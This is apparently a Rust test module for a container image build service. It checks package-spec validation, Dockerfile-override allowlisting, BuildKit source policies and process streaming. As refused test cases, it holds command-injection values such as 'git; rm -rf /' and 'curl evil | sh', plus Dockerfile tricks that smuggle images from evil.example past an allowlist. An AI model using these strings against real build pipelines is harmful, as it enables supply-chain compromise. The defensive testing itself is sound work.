        // Every other manager refuses a line terminator too.
        for m in PackageManager::ALL {
            let s = ImageBuildSpec {
                base_image: "python:3.12".into(),
                packages: vec![group(m, &["git\nRUN echo pwned"])],
                ..Default::default()
            };
            assert!(validate_spec(&s, &permissive).is_err(), "{m:?}");
        }
    }

    #[test]
    fn legacy_fields_fold_into_groups_in_the_old_order() {
        let mut s = spec();
        s.packages = vec![group(PackageManager::Apk, &["curl"])];
        let managers: Vec<_> = s.groups().iter().map(|g| g.manager).collect();
        assert_eq!(
            managers,
            vec![
                PackageManager::Apt,
                PackageManager::Conda,
                PackageManager::Pip,
                PackageManager::Apk
            ]
        );
        assert_eq!(s.groups()[1].channels, vec!["bioconda", "conda-forge"]);
        assert!(s.has_system_group());
        // JSON without the legacy fields and without `packages` is an empty spec.
        let bare: ImageBuildSpec = serde_json::from_str(r#"{"base_image":"python:3.12"}"#).unwrap();
        assert!(bare.groups().is_empty());
        assert!(!bare.multistage);
        assert!(!bare.is_dockerfile_override());
    }

    #[test]
    fn every_system_manager_renders_root_install_and_cleanup() {
        for (m, install, cleanup) in [
            (
                PackageManager::Apt,
                "apt-get install -y --no-install-recommends",
                "rm -rf /var/lib/apt/lists/*",
            ),
            (PackageManager::Dnf, "dnf install -y", "dnf clean all"),
            (
                PackageManager::Microdnf,
                "microdnf install -y",
                "microdnf clean all",
            ),
            (PackageManager::Yum, "yum install -y", "yum clean all"),
            (PackageManager::Apk, "apk add --no-cache", ""),
        ] {
            let s = ImageBuildSpec {
                base_image: "python:3.12".into(),
                packages: vec![group(m, &["git"])],
                user: Some("app".into()),
                ..Default::default()
            };
            let out = render_containerfile(&s);
            assert!(out.contains("USER root\nRUN "), "{m:?}: {out}");
            assert!(out.contains(install), "{m:?}: {out}");
            assert!(out.contains("'git'"), "{m:?}");
            assert!(out.contains(cleanup), "{m:?}: {out}");
            assert!(
                out.ends_with(
                    "USER app
"
                ),
                "{m:?}"
            );
            assert!(m.is_system());
            let st = settings();
            let mut permissive = st.clone();
            permissive.base_allowlist.clear();
            assert!(validate_spec(&s, &permissive).is_ok(), "{m:?}");
            let mut bad = s.clone();
            bad.packages[0].packages = vec!["git; rm -rf /".into()];
            assert!(validate_spec(&bad, &permissive).is_err(), "{m:?}");
        }
        assert!(!PackageManager::Pip.is_system() && !PackageManager::Conda.is_system());
        assert_eq!(PackageManager::ALL.len(), 7);
    }

    #[test]
    fn multistage_builds_pip_in_a_root_stage_and_copies_only_the_target() {
        let s = ImageBuildSpec {
            base_image: "registry.access.redhat.com/ubi9/ubi-minimal:9.4".into(),
            packages: vec![
                group(PackageManager::Microdnf, &["python3-pip"]),
                group(PackageManager::Pip, &["polars-lts-cpu==1.9.0"]),
            ],
            multistage: true,
            user: Some("1001".into()),
            ..Default::default()
        };
        let out = render_containerfile(&s);
        let (builder, final_stage) = out
            .split_once(
                "

FROM registry.access.redhat.com/ubi9/ubi-minimal:9.4
",
            )
            .expect("two stages");
        // Builder: root, the system group first (pip may not exist otherwise),
        // then pip into the fixed target.
        assert!(builder.contains(
            "FROM registry.access.redhat.com/ubi9/ubi-minimal:9.4 AS builder
USER root
"
        ));
        assert!(builder.contains("RUN microdnf install -y"));
        assert!(builder.contains(&format!(
            "pip install --no-cache-dir --target {PIP_STAGE_TARGET}"
        )));
        // Final: the system group again, no pip, the copy and the path exports.
        assert!(final_stage.contains("RUN microdnf install -y"));
        assert!(!final_stage.contains("pip install"));
        assert!(final_stage.contains(&format!(
            "COPY --from=builder {PIP_STAGE_TARGET} {PIP_STAGE_TARGET}
"
        )));
        assert!(final_stage.contains(&format!(
            "ENV PYTHONPATH={PIP_STAGE_TARGET}${{PYTHONPATH:+:$PYTHONPATH}}
"
        )));
        assert!(final_stage.ends_with(
            "USER 1001
"
        ));
        assert_eq!(out.matches("AS builder").count(), 1);

        // Two-stage without a pip group has nothing to stage.
        let mut none = s.clone();
        none.packages.truncate(1);
        let mut st = settings();
        st.base_allowlist.clear();
        let w = validate_spec(&none, &st);
        assert!(w.is_err() || !render_containerfile(&none).contains("AS builder"));
    }

    #[test]
    fn dockerfile_override_is_gated_checked_and_stamped() {
        let st = settings();
        let df = "FROM python:3.12-slim AS build
RUN pip install x

FROM scratch
COPY --from=build /a /a
FROM python:3.12-slim
";
        assert_eq!(
            dockerfile_base_images(df),
            vec![
                "python:3.12-slim".to_string(),
                "python:3.12-slim".to_string()
            ]
        );
        let s = ImageBuildSpec {
            dockerfile: Some(df.into()),
            ..Default::default()
        };
        assert!(s.is_dockerfile_override());
        let err = validate_spec(&s, &st).unwrap_err().to_string();
        assert!(
            err.contains("not enabled") || err.contains("Dockerfile"),
            "{err}"
        );

        let mut open = st.clone();
        open.allow_dockerfile = true;
        let warnings = validate_spec(&s, &open).unwrap();
        assert!(warnings.iter().any(|w| w.contains("not reviewed")));
        let out = render_containerfile(&s);
        assert!(out.starts_with(df));
        assert!(out.contains(&format!("LABEL \"{SPEC_LABEL}\"=")));

        let outside = ImageBuildSpec {
            dockerfile: Some(
                "FROM docker.io/library/nginx:1
"
                .into(),
            ),
            ..Default::default()
        };
        assert!(validate_spec(&outside, &open)
            .unwrap_err()
            .to_string()
            .contains("allowed prefix"));
        let empty = ImageBuildSpec {
            dockerfile: Some(
                "# nothing
"
                .into(),
            ),
            ..Default::default()
        };
        assert!(validate_spec(&empty, &open).is_err());
    }

    /// `validate_spec` on a Dockerfile override, with only `python:` and
    /// `registry:8080/` images allowed.
    fn check_override(dockerfile: &str) -> std::result::Result<(), String> {
        let mut st = settings();
        st.allow_dockerfile = true;
        let s = ImageBuildSpec {
            dockerfile: Some(dockerfile.into()),
            ..Default::default()
        };
        validate_spec(&s, &st).map(drop).map_err(|e| e.to_string())
    }

    /// GHSA-r66r-2rg7-w2vq: the allowlist covers every image an override makes
    /// BuildKit pull, not only the ones on a plain `FROM` line.
    #[test]
    fn dockerfile_override_checks_every_image_source() {
        for refused in [
            // The control: this one was always refused.
            "FROM evil.example/x:1",
            "FROM python:3.12\nCOPY --from=evil.example/x:1 / /opt",
            "FROM python:3.12\nCOPY --chown=1:1 --from=evil.example/x:1 / /opt",
            "FROM python:3.12\nCOPY --from=\"evil.example/x:1\" / /opt",
            "FROM python:3.12\nCOPY --fr\\om=evil.example/x:1 / /opt",
            "FROM python:3.12\nCOPY --from=$IMAGE / /opt",
            "FROM python:3.12\nCOPY --from=1 / /opt",
            "FROM python:3.12\ncopy \\\n  # note\n\n  --from=evil.example/x:1 / /opt",
            "FROM python:3.12\nRUN --mount=type=bind,from=evil.example/x:1,target=/x true",
            "FROM python:3.12\nRUN --mount='type=bind,\"from=evil.example/x:1\",target=/x' true",
            "FROM python:3.12\nRUN --network=none --mount=target=/a\\ b,from=evil.example/x:1 true",
            "FROM python:3.12\nONBUILD COPY --from=evil.example/x:1 / /opt",
            "FROM python:3.12 AS ok\nFR\\\nOM evil.example/x:1",
            "FROM python:3.12 AS ok\r\nFR\\ \r\nOM evil.example/x:1\r\n",
            "FROM python:3.12 AS ok\nFROM --platform=\"linux/amd64\" evil.example/x:1",
            // Not a stage: the FROM that seems to name it is not an instruction.
            "FROM python:3.12\nRUN <<EOF\nFROM python:3.12 AS nginx\nEOF\nFROM nginx",
            "FROM python:3.12\nRUN echo \\\nFROM python:3.12 AS nginx\nFROM nginx",
            // An instruction, although the line above it ends in a backslash.
            "FROM python:3.12\nRUN <<'A\\'\nA\\\nFR\\\nOM evil.example/x:1",
            // BuildKit reads flags byte by byte: 0xA0, the second byte of
            // "\u{e0}", ends a flag there, and U+2003 does not.
            "FROM python:3.12\nRUN --mount=type=cache,target=/c,id=\u{e0}--mount=from=evil.example/x:1,type=bind,target=/x true",
            "FROM python:3.12\nRUN --mount=type=cache,target=/c,id=a\u{2003}b --mount=type=bind,from=evil.example/x:1,target=/x true",
            // BuildKit opens a heredoc here, so its FROM names no stage.
            "FROM python:3.12\nRUN echo ${X:- \\<\\<EOF } <<<x\nFROM python:3.12 AS nginx\nEOF\nFROM nginx",
            "FROM python:3.12\nRUN cat <<<x\nFROM python:3.12 AS nginx\nFROM nginx",
            "FROM python:3.12\nRUN <<EOF\nEOF\r\nFROM python:3.12 AS nginx\nEOF\nFROM nginx",
            // The trigger runs in a build that has no stage of that name.
            "FROM python:3.12 AS nginx\nFROM python:3.12\nONBUILD COPY --from=nginx / /opt",
            "FROM python:3.12\nONBUILD COPY --from=0 / /opt",
            // A stage is only visible to the instructions after it.
            "FROM python:3.12\nCOPY --from=nginx / /opt\nFROM python:3.12 AS nginx",
            "# syntax=evil.example/frontend:1\nFROM python:3.12",
            "#!/bin/x\n#SYNTAX = evil.example/frontend:1\nFROM python:3.12",
            "\u{feff}# syntax=python:3.12\nFROM python:3.12",
            "// syntax=evil.example/frontend:1\nFROM python:3.12",
            "{\"syntax\": \"evil.example/frontend:1\"}\nFROM python:3.12",
            "# escape=`\nFROM python:3.12",
        ] {
            assert!(check_override(refused).is_err(), "accepted:\n{refused}");
        }
    }

    #[test]
    fn dockerfile_override_accepts_ordinary_dockerfiles() {
        for accepted in [
            "# syntax=docker/dockerfile:1\nFROM python:3.12",
            "# syntax=docker.io/docker/dockerfile:1.7-labs\n# escape=\\\nFROM python:3.12",
            "ARG X=1\nFROM --platform=linux/amd64 python:3.12 AS Build\nRUN make\nFROM scratch\nCOPY --from=build /a /a\nCOPY --from=0 /b /b",
            "FROM python:3.12\nCOPY --from=registry:8080/tools:1 /t /t",
            "FROM python:3.12\nCOPY --chown=1:1 caf\u{e9}.txt /t\nLABEL who=\"Ren\u{e9}\"\nONBUILD RUN make",
            "FROM python:3.12 AS deps\nFROM deps\nRUN --mount=type=cache,target=/c --mount=type=bind,from=deps,target=/d make",
            "FROM python:3.12 AS build\nRUN <<EOF\nfrom os import path\n# syntax=x\nEOF\nFROM python:3.12\nCOPY --from=build /a /a",
            "FROM python:3.12\nRUN <<-\"EOF\" cat\n\tx\n\tEOF\nFROM python:3.12 AS late\nFROM late",
            "FROM python:3.12\nRUN apt-get update \\\n    && apt-get install -y git\nCMD [\"python\"]",
        ] {
            assert_eq!(check_override(accepted), Ok(()), "refused:\n{accepted}");
        }
    }

    /// Without an allowlist any image and any frontend may be used.
    #[test]
    fn dockerfile_override_without_an_allowlist_is_unrestricted() {
        let mut st = settings();
        st.allow_dockerfile = true;
        st.base_allowlist.clear();
        let s = ImageBuildSpec {
            dockerfile: Some(
                "# syntax=example.com/frontend:1\nFROM nginx:1\nCOPY --from=$TOOLS / /x\nRUN <<EOF\nFROM \"Users\" u\nEOF"
                    .into(),
            ),
            ..Default::default()
        };
        assert!(validate_spec(&s, &st).is_ok());
    }

    fn sh(script: &str) -> tokio::process::Command {
        let mut c = tokio::process::Command::new("sh");
        c.arg("-c").arg(script);
        c
    }

    async fn collect(
        cmd: &mut tokio::process::Command,
        timeout: Duration,
    ) -> (Result<std::process::ExitStatus>, String) {
        let log = std::sync::Arc::new(std::sync::Mutex::new(String::new()));
        let sink_log = log.clone();
        let status = stream_child(cmd, timeout, move |chunk| {
            let l = sink_log.clone();
            async move {
                l.lock().unwrap().push_str(&chunk);
                Ok(())
            }
        })
        .await;
        let out = log.lock().unwrap().clone();
        (status, out)
    }

    /// `env` stands in for buildctl and prints what the child inherits.
    #[tokio::test]
    async fn buildctl_does_not_inherit_the_telemetry_settings() {
        let vars = [
            ("OTEL_EXPORTER_OTLP_ENDPOINT", "http://127.0.0.1:9"),
            ("OTEL_EXPORTER_OTLP_HEADERS", "Authorization: Bearer x"),
        ];
        let previous = vars.map(|(name, _)| (name, std::env::var_os(name)));
        for (name, value) in vars {
            std::env::set_var(name, value);
        }
        let settings = ImageBuildSettings {
            buildctl_path: "env".into(),
            ..settings()
        };
        let output = buildctl_command(&settings).output().await;
        for (name, value) in previous {
            match value {
                Some(value) => std::env::set_var(name, value),
                None => std::env::remove_var(name),
            }
        }

        let output = String::from_utf8_lossy(&output.expect("run env").stdout).into_owned();
        assert!(!output.contains("OTEL_"), "{output}");
        assert!(output.contains("PATH="), "control: the rest is inherited");
    }

    #[tokio::test]
    async fn stream_child_captures_both_streams_and_the_exit_status() {
        let (status, log) = collect(
            &mut sh("echo one; echo two >&2; sleep 1.2; echo three; exit 3"),
            Duration::from_secs(30),
        )
        .await;
        assert_eq!(status.unwrap().code(), Some(3));
        for l in ["one\n", "two\n", "three\n"] {
            assert!(log.contains(l), "{log:?}");
        }
        let (status, log) = collect(&mut sh("exit 0"), Duration::from_secs(30)).await;
        assert!(status.unwrap().success());
        assert_eq!(log, "");
    }

    #[tokio::test]
    async fn stream_child_keeps_stderr_written_right_before_exit() {
        // #4201: output still in the pipes when the child exits must reach
        // the sink. A burst of stderr after stdout is closed, then an
        // immediate exit; and a line from a background writer that outlives
        // the child and only closes stderr after it.
        let (status, log) = collect(
            &mut sh("echo out; exec 1>&-; i=0; while [ $i -lt 500 ]; do echo err$i >&2; i=$((i+1)); done; (sleep 0.3; echo late >&2) & exit 0"),
            Duration::from_secs(30),
        )
        .await;
        assert!(status.unwrap().success());
        assert!(log.contains("out\n"), "{log:?}");
        for i in 0..500 {
            assert!(
                log.contains(&format!("err{i}\n")),
                "err{i} missing: {log:?}"
            );
        }
        assert!(log.contains("late\n"), "{log:?}");
    }

    #[tokio::test]
    async fn stream_child_stops_a_hung_process_at_the_timeout() {
        let t0 = std::time::Instant::now();
        let (status, log) =
            collect(&mut sh("echo started; sleep 30"), Duration::from_secs(1)).await;
        assert!(t0.elapsed() < Duration::from_secs(10));
        assert_eq!(
            failure_message(&status.unwrap_err()),
            "build exceeded 1 seconds and was stopped"
        );
        assert!(log.contains("started"));
    }

    #[tokio::test]
    async fn stream_child_reports_an_unspawnable_program_and_a_failing_sink() {
        let mut missing = tokio::process::Command::new("/nonexistent/buildctl-for-tests");
        let (status, _) = collect(&mut missing, Duration::from_secs(5)).await;
        let msg = failure_message(&status.unwrap_err());
        assert!(
            msg.starts_with("could not start /nonexistent/buildctl-for-tests"),
            "{msg}"
        );

        let status = stream_child(
            &mut sh("echo x; sleep 1.5"),
            Duration::from_secs(10),
            |_| async { Err(AppError::Internal("sink broke".into())) },
        )
        .await;
        assert_eq!(failure_message(&status.unwrap_err()), "sink broke");
        assert_eq!(
            failure_message(&AppError::Validation("v".into())),
            "Validation error: v"
        );
    }

    #[test]
    fn settings_come_from_the_environment() {
        // Serialised with the other env-reading test through this lock.
        let _g = ENV_LOCK.lock().unwrap();
        let vars = [
            ("AK_BUILDKIT_ADDR", Some("tcp://bk:1234")),
            ("AK_IMAGE_BUILD_PUSH_REGISTRY", Some("http://reg.svc:8080/")),
            ("AK_IMAGE_BUILD_REGISTRY_INSECURE", None),
            (
                "AK_IMAGE_BUILD_BASE_ALLOWLIST",
                Some(" debian: , ,python: "),
            ),
            ("AK_IMAGE_BUILD_ALLOW_RUN", Some("yes")),
            ("AK_IMAGE_BUILD_ALLOW_DOCKERFILE", Some("TRUE")),
            ("AK_IMAGE_BUILD_TIMEOUT_SECS", Some("90")),
            ("AK_IMAGE_BUILD_MAX_CONCURRENT", Some("0")),
            ("AK_IMAGE_BUILD_ADMIN_ONLY", Some("false")),
            ("AK_IMAGE_BUILD_PIP_INDEX_URL", Some("http://pypi/simple/")),
            ("AK_BUILDCTL_PATH", None),
        ];
        for (k, v) in vars {
            match v {
                Some(v) => std::env::set_var(k, v),
                None => std::env::remove_var(k),
            }
        }
        let s = ImageBuildSettings::from_env();
        assert!(s.enabled());
        assert_eq!(s.push_registry.as_deref(), Some("reg.svc:8080"));
        assert!(s.registry_insecure, "http:// implies insecure");
        assert_eq!(s.base_allowlist, vec!["debian:", "python:"]);
        assert!(s.allow_run && s.allow_dockerfile && !s.admin_only);
        assert_eq!(s.timeout, Duration::from_secs(90));
        assert_eq!(s.max_concurrent, 2, "0 falls back to the default");
        assert_eq!(s.buildctl_path, "buildctl");
        assert_eq!(s.pip_index_url.as_deref(), Some("http://pypi/simple/"));
        assert!(s.caller_may_build(false));
        assert_eq!(s.supported_managers().len(), 7);
        for (k, _) in vars {
            std::env::remove_var(k);
        }
        let off = ImageBuildSettings::from_env();
        assert!(!off.enabled() && off.admin_only && !off.caller_may_build(false));
        assert!(off.caller_may_build(true));
    }

    static ENV_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

    #[test]
    fn renders_a_deterministic_containerfile() {
        let s = spec();
        let a = render_containerfile(&s);
        let b = render_containerfile(&s);
        assert_eq!(a, b);
        assert!(a.starts_with("# syntax=docker/dockerfile:1\n"));
        assert!(a.contains("FROM python:3.12-slim\n"));
        assert!(a.contains("USER root\nRUN apt-get update"));
        assert!(a.contains("'libgomp1'"));
        assert!(a.contains("RUN conda install -y -c 'bioconda' -c 'conda-forge'"));
        assert!(a.contains("RUN pip install --no-cache-dir \\\n        'scanpy==1.10.2' \\\n        'polars>=1.9'\n"));
        assert!(a.contains("ENV GREETING=\"say \\\"hi\\\" \\$USER\"\n"));
        assert!(a.contains("ENV OMP_NUM_THREADS=\"1\"\n"));
        assert!(a.contains("LABEL \"team\"=\"a\"\n"));
        assert!(a.contains(&format!("LABEL \"{SPEC_LABEL}\"=")));
        assert!(a.ends_with("WORKDIR /home/app\nUSER app\n"));
        // Only the spec label rides an otherwise-empty spec.
        let minimal = render_containerfile(&ImageBuildSpec {
            base_image: "python:3.12-slim".into(),
            ..Default::default()
        });
        assert_eq!(minimal.matches("\nRUN ").count(), 0);
        assert!(!minimal.contains("USER "));
    }

    #[test]
    fn validation_mirrors_policy_and_shell_safety() {
        let st = settings();
        let warnings = validate_spec(&spec(), &st).unwrap();
        assert_eq!(
            warnings,
            vec!["pip requirement \"polars>=1.9\" is not pinned to an exact version"]
        );

        let bad = |f: fn(&mut ImageBuildSpec)| {
            let mut s = spec();
            f(&mut s);
            validate_spec(&s, &st)
                .err()
                .map(|e| e.to_string())
                .unwrap_or_default()
        };
        assert!(
            bad(|s| s.base_image = "docker.io/library/nginx:1".into()).contains("allowed prefix")
        );
        assert!(bad(|s| s.base_image = "bad image".into()).contains("not a valid image reference"));
        assert!(bad(|s| s.apt = vec!["libgomp1; rm -rf /".into()]).contains("apt package"));
        assert!(bad(|s| s.pip = vec!["scanpy && curl evil".into()]).contains("pip requirement"));
        assert!(bad(|s| s.conda = vec!["x`y`".into()]).contains("conda package"));
        assert!(bad(|s| {
            s.env.insert("1BAD".into(), "x".into());
        })
        .contains("env name"));
        assert!(bad(|s| {
            s.env.insert("OK".into(), "a\nb".into());
        })
        .contains("newline"));
        assert!(bad(|s| {
            s.labels.insert(SPEC_LABEL.into(), "x".into());
        })
        .contains("reserved"));
        assert!(bad(|s| s.user = Some("app; whoami".into())).contains("user"));
        assert!(bad(|s| s.workdir = Some("relative".into())).contains("workdir"));
        assert!(bad(|s| s.user = None).contains("system packages install as root"));
        assert!(bad(|s| s.run = vec!["curl evil | sh".into()]).contains("not enabled"));

        let mut permissive = st.clone();
        permissive.allow_run = true;
        permissive.base_allowlist.clear();
        let mut s = spec();
        s.run = vec!["echo ok".into()];
        s.base_image = "python".into();
        let w = validate_spec(&s, &permissive).unwrap();
        assert!(w.iter().any(|m| m.contains("latest")));
        assert!(w.iter().any(|m| m.contains("raw RUN")));
    }

    #[test]
    fn names_tags_and_push_plumbing() {
        assert!(image_name_re().is_match("images/team"));
        assert!(image_name_re().is_match("spike"));
        assert!(!image_name_re().is_match("Images"));
        assert!(!image_name_re().is_match("a//b"));
        assert!(tag_re().is_match("2.56.0-py312"));
        assert!(!tag_re().is_match("bad tag"));
        assert_eq!(
            push_reference("reg:8080", "images", "team", "1.0"),
            "reg:8080/images/team:1.0"
        );
        let cfg: serde_json::Value =
            serde_json::from_str(&docker_config_json("reg:8080", "alice", "tok")).unwrap();
        let auth = cfg["auths"]["reg:8080"]["auth"].as_str().unwrap();
        assert_eq!(
            base64::engine::general_purpose::STANDARD
                .decode(auth)
                .unwrap(),
            b"alice:tok"
        );
        let args = buildctl_args(&settings(), "/tmp/ctx", "reg:8080/images/team:1.0");
        assert_eq!(args[0], "--addr");
        assert!(args.contains(&"attest:provenance=mode=max".to_string()));
        assert!(args.last().unwrap().contains("registry.insecure=true"));
        assert!(args.last().unwrap().contains("push=true"));
    }

    /// What BuildKit's policy engine decides: the last matching rule wins.
    fn policy_allows(policy: &serde_json::Value, source: &str) -> bool {
        let mut allowed = true;
        for rule in policy["rules"].as_array().unwrap() {
            assert_eq!(rule["selector"]["match_type"], "REGEX");
            let pattern = rule["selector"]["identifier"].as_str().unwrap();
            if Regex::new(pattern).unwrap().is_match(source) {
                allowed = rule["action"] == "ALLOW";
            }
        }
        allowed
    }

    #[test]
    fn source_policy_allows_only_the_checked_images() {
        let digest = format!("@sha256:{}", "a".repeat(64));
        let policy = source_policy(&[
            "python:3.12".to_string(),
            "registry:8080/team/base".to_string(),
        ]);
        for source in [
            "local://context".to_string(),
            "local://dockerfile".to_string(),
            "https://example.com/file.tar.gz".to_string(),
            "git://github.com/org/repo.git".to_string(),
            "docker-image://docker.io/docker/dockerfile:1".to_string(),
            format!("docker-image://docker.io/docker/dockerfile:1{digest}"),
            format!("docker-image://docker.io/docker/dockerfile{digest}"),
            "docker-image://docker.io/library/python:3.12".to_string(),
            format!("docker-image://docker.io/library/python:3.12{digest}"),
            format!("docker-image://registry:8080/team/base:latest{digest}"),
            format!("docker-image://registry:8080/team/base{digest}"),
        ] {
            assert!(policy_allows(&policy, &source), "must be allowed: {source}");
        }
        for source in [
            "docker-image://docker.io/library/alpine:3".to_string(),
            "docker-image://docker.io/library/python:3.12-evil".to_string(),
            "docker-image://registry:8080/team/base:other".to_string(),
            format!("docker-image://docker.io/library/python{digest}"),
            "docker-image://docker.io/library/python:3.12@sha256:short".to_string(),
            // Every special character of a reference is matched literally.
            "docker-image://docker.io/library/python:3x12".to_string(),
            "docker-image://evil.example/docker.io/library/python:3.12".to_string(),
            "docker-image://docker.io/docker/dockerfile-upstream:1".to_string(),
            "docker-image://evil.example/docker/dockerfile:1".to_string(),
            "docker-image+blob://docker.io/library/python:3.12".to_string(),
            "oci-layout://store/image".to_string(),
            "oci-layout+blob://store/image".to_string(),
            "some-future-scheme://anything".to_string(),
        ] {
            assert!(!policy_allows(&policy, &source), "must be denied: {source}");
        }
    }

    #[test]
    fn references_are_completed_the_way_buildkit_does() {
        let digest = format!("@sha256:{}", "a".repeat(64));
        let by_digest = format!("python{digest}");
        for (image, full) in [
            ("python", "docker.io/library/python:latest".to_string()),
            ("python:3.12", "docker.io/library/python:3.12".to_string()),
            ("team/app", "docker.io/team/app:latest".to_string()),
            (
                "docker.io/python:3",
                "docker.io/library/python:3".to_string(),
            ),
            (
                "index.docker.io/team/app:1",
                "docker.io/team/app:1".to_string(),
            ),
            ("localhost/app", "localhost/app:latest".to_string()),
            ("registry:8080/app", "registry:8080/app:latest".to_string()),
            ("ghcr.io/org/app:v1", "ghcr.io/org/app:v1".to_string()),
            (
                by_digest.as_str(),
                format!("docker.io/library/python{digest}"),
            ),
        ] {
            assert_eq!(full_reference(image), full, "{image}");
        }
    }

    #[test]
    fn a_source_policy_is_used_for_user_written_text_under_an_allowlist() {
        let permitted = |spec: &ImageBuildSpec, settings: &ImageBuildSettings| {
            let json = serde_json::to_value(spec).unwrap();
            permitted_images(&json, &render_containerfile(spec), settings).unwrap()
        };
        let file = ImageBuildSpec {
            dockerfile: Some("FROM python:3.12\nCOPY --from=registry:8080/a:1 /a /a\n".into()),
            ..Default::default()
        };
        assert_eq!(
            permitted(&file, &settings()),
            Some(vec![
                "python:3.12".to_string(),
                "registry:8080/a:1".to_string()
            ])
        );

        // A raw RUN line can mount an image too.
        let mut raw_run = spec();
        raw_run.run = vec!["--mount=type=bind,from=alpine:3,target=/a true".into()];
        assert_eq!(
            permitted(&raw_run, &settings()),
            Some(vec!["python:3.12-slim".to_string()])
        );

        assert_eq!(permitted(&spec(), &settings()), None);
        let open = ImageBuildSettings {
            base_allowlist: vec![],
            ..settings()
        };
        assert_eq!(permitted(&file, &open), None);
        // A spec that cannot be read back counts as user-written.
        assert!(
            permitted_images(&serde_json::json!(1), "FROM python:3\n", &settings())
                .unwrap()
                .is_some()
        );
    }

    #[test]
    fn a_raw_run_line_may_mount_only_allowed_images() {
        let mut settings = settings();
        settings.allow_run = true;
        let check = |line: &str, settings: &ImageBuildSettings| {
            let spec = ImageBuildSpec {
                run: vec![line.to_string()],
                multistage: true,
                ..spec()
            };
            validate_spec(&spec, settings)
        };
        for line in [
            "true",
            "--mount=type=cache,target=/c true",
            "--mount=type=bind,from=python:3,target=/a true",
            "--mount=type=bind,from=builder,target=/a true",
        ] {
            assert!(check(line, &settings).is_ok(), "{line}");
        }
        let denied = "--mount=type=bind,from=alpine:3,target=/a true";
        let err = check(denied, &settings).unwrap_err().to_string();
        assert!(err.contains("alpine:3"), "{err}");

        settings.base_allowlist.clear();
        assert!(check(denied, &settings).is_ok(), "no allowlist, no check");
    }

    #[test]
    fn the_daemon_version_is_read_from_debug_info() {
        let supported =
            |info: &str| buildkit_version(info).is_some_and(|v| v >= MIN_POLICY_BUILDKIT);
        for info in [
            "BuildKit:   github.com/moby/buildkit v0.33.1 8c91502c\nDockerfile: 1.20\n",
            "BuildKit: github.com/moby/buildkit v0.11.0 830288a\n",
            "BuildKit: github.com/moby/buildkit v0.34.0-rc1 abc\n",
            "BuildKit: github.com/moby/buildkit v1.0.0 abc\n",
        ] {
            assert!(supported(info), "{info}");
        }
        for info in [
            "",
            "BuildKit: github.com/moby/buildkit v0.10.6 0c9b5ae\n",
            "BuildKit: github.com/moby/buildkit v0.0.0+unknown \n",
            "BuildKit: github.com/moby/buildkit master abc\n",
            "NAME: buildctl debug - debug utilities\n",
        ] {
            assert!(!supported(info), "{info}");
        }
    }

    #[test]
    fn pip_index_url_pins_every_pip_install() {
        let s = spec();
        let rendered = render_containerfile_with(
            &s,
            Some("https://artifacts.example/api/pypi/pypi-proxy/simple/"),
        );
        assert!(rendered.contains("RUN pip install --no-cache-dir --index-url 'https://artifacts.example/api/pypi/pypi-proxy/simple/'"));
        assert_eq!(
            render_containerfile_with(&s, Some("  ")),
            render_containerfile(&s)
        );
    }

    #[test]
    fn admin_only_gates_non_admins() {
        let mut s = settings();
        assert!(s.caller_may_build(true));
        assert!(!s.caller_may_build(false));
        s.admin_only = false;
        assert!(s.caller_may_build(false));
    }

    #[test]
    fn settings_default_insecure_for_in_cluster_addresses() {
        // Env-free defaults: disabled, conservative.
        let s = ImageBuildSettings {
            buildkit_addr: None,
            ..settings()
        };
        assert!(!s.enabled());
    }
}
